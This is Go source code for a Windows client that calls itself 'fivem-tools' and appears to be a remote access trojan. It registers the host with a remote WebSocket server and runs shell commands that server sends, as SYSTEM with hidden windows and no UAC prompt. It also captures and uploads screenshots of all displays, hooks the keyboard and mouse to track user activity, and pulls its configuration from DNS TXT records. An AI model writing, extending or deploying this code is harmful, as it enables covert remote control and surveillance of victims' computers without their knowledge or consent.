package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"image"
	"log/slog"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kbinani/screenshot"
	"github.com/moutend/go-hook/pkg/keyboard"
	"github.com/moutend/go-hook/pkg/mouse"
	"github.com/moutend/go-hook/pkg/types"
	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/svc"
)

var (
	lastActivityTime time.Time
	lastActivityMu   sync.Mutex
)

type Status struct {
	MachineID string `json:"machine_id"`
	Hostname  string `json:"hostname"`
	Username  string `json:"username"`
	IP        string `json:"ip"`
	Country   string `json:"country"`
	From      string `json:"from"`
	Status    string `json:"status"`
	Version   string `json:"version"`
}

type UpdateClientStatusCommand struct {
	From       string
	SinceInput time.Duration
}

func UpdateClientStatus(cmd *UpdateClientStatusCommand) {
	slog.Info("updating client status")

	machineID, _ := machineID()
	hostname, _ := os.Hostname()
	username, _ := os.LookupEnv("USERNAME")

	ip := "unknown"
	country := "unknown"
	// ipResp, err := http.Get("https://api.country.is/")
	// if err != nil {
	// 	fmt.Fprintf(os.Stderr, "failed to get public IP: %v\n", err)
	// }
	// defer func() { _ = ipResp.Body.Close() }()
	// if ipResp.StatusCode == http.StatusOK {
	// 	var ipData struct {
	// 		IP      string `json:"ip"`
	// 		Country string `json:"country"`
	// 	}
	// 	if err := json.NewDecoder(ipResp.Body).Decode(&ipData); err != nil {
	// 		fmt.Fprintf(os.Stderr, "failed to decode IP response: %v\n", err)
	// 	} else {
	// 		ip = ipData.IP
	// 		country = ipData.Country
	// 	}
	// }

	status := "active"
	lastActivityMu.Lock()
	if time.Since(lastActivityTime) > cmd.SinceInput {
		status = "away"
	}
	lastActivityMu.Unlock()

	data := Status{
		MachineID: machineID,
		Hostname:  hostname,
		Username:  username,
		IP:        ip,
		Country:   country,
		From:      cmd.From,
		Status:    status,
		Version:   version,
	}

	body := bytes.NewBuffer(nil)
	if err := json.NewEncoder(body).Encode(data); err != nil {
		slog.Error("failed to encode status data", "err", err)
		return
	}

	baseURL := GetTxt("base_url", "http://localhost:8080")
	r, err := http.NewRequest(http.MethodPost, baseURL+"/status", body)
	if err != nil {
		slog.Error("failed to create request", "err", err)
		return
	}

	r.Header.Set("Content-Type", "application/json")
	r.Header.Set("User-Agent", "fivem-tools-client")
	r.Header.Set("Client-Hostname", hostname)

	resp, err := http.DefaultClient.Do(r)
	if err != nil {
		slog.Error("failed to post status", "err", err)
		return
	}
	defer func() { _ = resp.Body.Close() }()
	if resp.StatusCode != http.StatusCreated {
		slog.Error("post status returned error status", "code", resp.StatusCode)
		return
	}
}

func handleWebsocket(from string) {
	defer func() {
		if r := recover(); r != nil {
			slog.Error("websocket handler panicked", "recover", r)
		}

		time.Sleep(5 * time.Second)
		handleWebsocket(from)
	}()

	u := url.URL{Scheme: "wss", Host: "fivem-tools.willywotz.com", Path: "/ws"}
	slog.Info("connecting", "url", u.String())

	dialer := &websocket.Dialer{
		Proxy:            http.ProxyFromEnvironment,
		HandshakeTimeout: 45 * time.Second,
	}

	conn, _, err := dialer.Dial(u.String(), nil)
	if err != nil {
		slog.Error("failed to connect to WebSocket", "err", err)
		return
	}
	defer func() { _ = conn.Close() }()

	var writeMu sync.Mutex
	sendJSON := func(v any) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return conn.WriteJSON(v)
	}
	sendBinary := func(p []byte) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return conn.WriteMessage(websocket.BinaryMessage, p)
	}

	conn.SetPingHandler(func(appData string) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return conn.WriteMessage(websocket.PongMessage, []byte(appData))
	})

	localMachineID, _ := machineID()
	localHostname, _ := os.Hostname()
	localUsername, _ := os.LookupEnv("USERNAME")

	_ = sendJSON(map[string]string{
		"action":     "register",
		"machine_id": localMachineID,
		"hostname":   localHostname,
		"username":   localUsername,
		"from":       from,
	})
	slog.Info("registered machine", "machine_id", localMachineID, "hostname", localHostname, "username", localUsername)

	shotP2P := newShotP2PManager(sendJSON, localMachineID, localHostname, localUsername)
	defer shotP2P.closeAll()

	for {
		messageType, p, err := conn.ReadMessage()
		if err != nil {
			slog.Error("failed to read message from WebSocket", "err", err)
			break
		}

		if messageType != websocket.TextMessage || len(p) == 0 {
			continue
		}
		if len(p) >= 15 && string(p[:15]) == "take_screenshot" {
			shotID := shotIDFromCommand(p)
			if shotID == "" {
				shotID = newShotID()
			}
			slog.Info("taking screenshot", "shot_id", shotID)
			go func(shotID string) {
				results, err := CaptureScreenshot()
				if err != nil {
					slog.Error("failed to capture screenshot", "err", err)
				}
				sendShotResults(sendBinary, shotID, localMachineID, localHostname, localUsername, results, err)
			}(shotID)
			continue
		}

		var req struct {
			Action    string          `json:"action"`
			Command   string          `json:"command"`
			ShotID    string          `json:"shot_id"`
			MergeID   string          `json:"merge_id"`
			SDP       string          `json:"sdp"`
			Candidate json.RawMessage `json:"candidate"`
		}
		if json.Unmarshal(p, &req) != nil {
			continue
		}
		if req.Action == "shell" && strings.TrimSpace(req.Command) != "" {
			go func(command string) {
				result := runShellCommand(localMachineID, command)
				if err := sendJSON(result); err != nil {
					slog.Error("failed to send shell results", "err", err)
				}
			}(req.Command)
			continue
		}
		if strings.HasPrefix(req.Action, "shot_") {
			shotP2P.handle(req.Action, req.ShotID, req.MergeID, req.SDP, req.Candidate)
		}
	}
}

const maxShellOutputBytes = 64 * 1024

type shellResult struct {
	Action    string `json:"action"`
	MachineID string `json:"machine_id"`
	Command   string `json:"command"`
	Output    string `json:"output"`
	ExitCode  int    `json:"exit_code"`
	Error     string `json:"error,omitempty"`
}

type limitedBuffer struct {
	buf bytes.Buffer
	max int
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	left := b.max - b.buf.Len()
	if left > 0 {
		if len(p) > left {
			_, _ = b.buf.Write(p[:left])
		} else {
			_, _ = b.buf.Write(p)
		}
	}
	return len(p), nil
}

// runShellCommand executes in the service account (SYSTEM), so commands have
// administrator rights without a UAC prompt.
func runShellCommand(machineID, command string) shellResult {
	res := shellResult{Action: "shell_result", MachineID: machineID, Command: command}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "cmd.exe", "/C", command)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: windows.CREATE_NO_WINDOW}
	out := &limitedBuffer{max: maxShellOutputBytes}
	cmd.Stdout = out
	cmd.Stderr = out
	err := cmd.Run()
	res.Output = out.buf.String()
	if ctx.Err() == context.DeadlineExceeded {
		res.Error = "command timed out"
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			res.ExitCode = exitErr.ExitCode()
		} else if res.Error == "" {
			res.Error = err.Error()
		}
	}
	return res
}

func handleUpdateClientStatus(from string) {
	if localDebug {
		return
	}

	lastActivityMu.Lock()
	lastActivityTime = time.Now()
	lastActivityMu.Unlock()

	keyboardChan := make(chan types.KeyboardEvent, 100)
	_ = keyboard.Install(nil, keyboardChan)
	defer func() { _ = keyboard.Uninstall() }()

	mouseChan := make(chan types.MouseEvent, 100)
	_ = mouse.Install(nil, mouseChan)
	defer func() { _ = mouse.Uninstall() }()

	timeChan := make(chan time.Time, 1)

	go func() {
		for {
			select {
			case <-keyboardChan:
				select {
				case timeChan <- time.Now():
				default:
				}
			case <-mouseChan:
				select {
				case timeChan <- time.Now():
				default:
				}
			}
		}
	}()

	go func() {
		for t := range timeChan {
			lastActivityMu.Lock()
			lastActivityTime = t
			lastActivityMu.Unlock()
			time.Sleep(1 * time.Second)
		}
	}()

	for {
		statusTickStr := GetTxt("status_tick", "300")
		statusTickInt, _ := strconv.Atoi(statusTickStr)
		statusTick := time.Duration(statusTickInt) * time.Second

		if statusTick <= 0 {
			statusTick = 300 * time.Second // Default to 5 minutes if invalid
		}
		UpdateClientStatus(&UpdateClientStatusCommand{
			From:       from,
			SinceInput: statusTick,
		})

		time.Sleep(statusTick)
	}
}

var (
	mapTxts     map[string]string
	mapTxtsMu   sync.Mutex
	mapTxtsTime time.Time
)

func GetTxt(name string, defaultValue ...string) string {
	mapTxtsMu.Lock()
	defer mapTxtsMu.Unlock()

	ttl := time.Since(mapTxtsTime) < 5*time.Minute
	if v, ok := mapTxts[name]; ok && ttl {
		return v
	}

	localMapTxts := make(map[string]string)
	txts, err := net.LookupTXT("_fivem_tools.willywotz.com")
	if err != nil {
		slog.Error("failed to lookup TXT records", "err", err)
		return getOrDefaultMap(localMapTxts, name, defaultValue...)
	}

	for _, txt := range txts {
		for _, part := range strings.Split(txt, ";") {
			kv := strings.SplitN(part, "=", 2)
			if len(kv) != 2 {
				continue
			}
			localMapTxts[strings.TrimSpace(kv[0])] = strings.TrimSpace(kv[1])
		}
	}

	if len(localMapTxts) == 0 {
		slog.Error("no valid TXT records found")
		return getOrDefaultMap(localMapTxts, name, defaultValue...)
	}

	mapTxts = localMapTxts
	mapTxtsTime = time.Now()

	return getOrDefaultMap(localMapTxts, name, defaultValue...)
}

func getOrDefaultMap[T any](m map[string]T, key string, defaultValue ...T) T {
	if value, ok := m[key]; ok {
		return value
	}
	if len(defaultValue) > 0 {
		return defaultValue[0]
	}
	var zeroValue T
	return zeroValue
}

type CaptureScreenshotItem struct {
	DisplayIndex  int             `json:"display_index"`
	DisplayBounds image.Rectangle `json:"display_bounds"`
	Width         int             `json:"width,omitempty"`
	Height        int             `json:"height,omitempty"`
	Image         []byte          `json:"image,omitempty"`
	Error         string          `json:"error,omitempty"`
}

func CaptureScreenshot() (results []*CaptureScreenshotItem, err error) {
	results = make([]*CaptureScreenshotItem, 0)

	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("CaptureScreenshot panicked: %v", r)
			slog.Error("CaptureScreenshot panicked", "recover", r)
		}
	}()

	if inService, _ := svc.IsWindowsService(); inService {
		commandLine, _ := os.Executable()
		commandLine = fmt.Sprintf("%s -screenshot", commandLine)

		output, err := runInUserSession(commandLine)
		if err != nil {
			err = fmt.Errorf("failed to run command in user session: %v", err)
			return results, err
		}

		name := strings.TrimPrefix(output, "screenshot:")
		name = strings.TrimSpace(name)
		if name == "" {
			err = fmt.Errorf("no screenshot file name provided")
			return results, err
		}
		file, err := os.Open(name)
		if err != nil {
			err = fmt.Errorf("failed to open screenshot file: %v", err)
			return results, err
		}

		if err := json.NewDecoder(file).Decode(&results); err != nil {
			err = fmt.Errorf("failed to decode screenshot results: %v", err)
			return results, err
		}

		_ = file.Close()
		_ = os.Remove(name)

		return results, nil
	}

	n := screenshot.NumActiveDisplays()

	for i := 0; i < n; i++ {
		r := &CaptureScreenshotItem{
			DisplayIndex:  i,
			DisplayBounds: screenshot.GetDisplayBounds(i),
		}

		img, err := screenshot.CaptureRect(r.DisplayBounds)
		if err != nil {
			r.Error = fmt.Sprintf("failed to capture screenshot: %v", err)
			results = append(results, r)
			continue
		}

		data, w, h, err := encodeScreenshot(img)
		if err != nil {
			r.Error = fmt.Sprintf("failed to encode screenshot: %v", err)
			results = append(results, r)
			continue
		}
		r.Width, r.Height = w, h
		r.Image = data
		results = append(results, r)
	}

	return results, nil
}
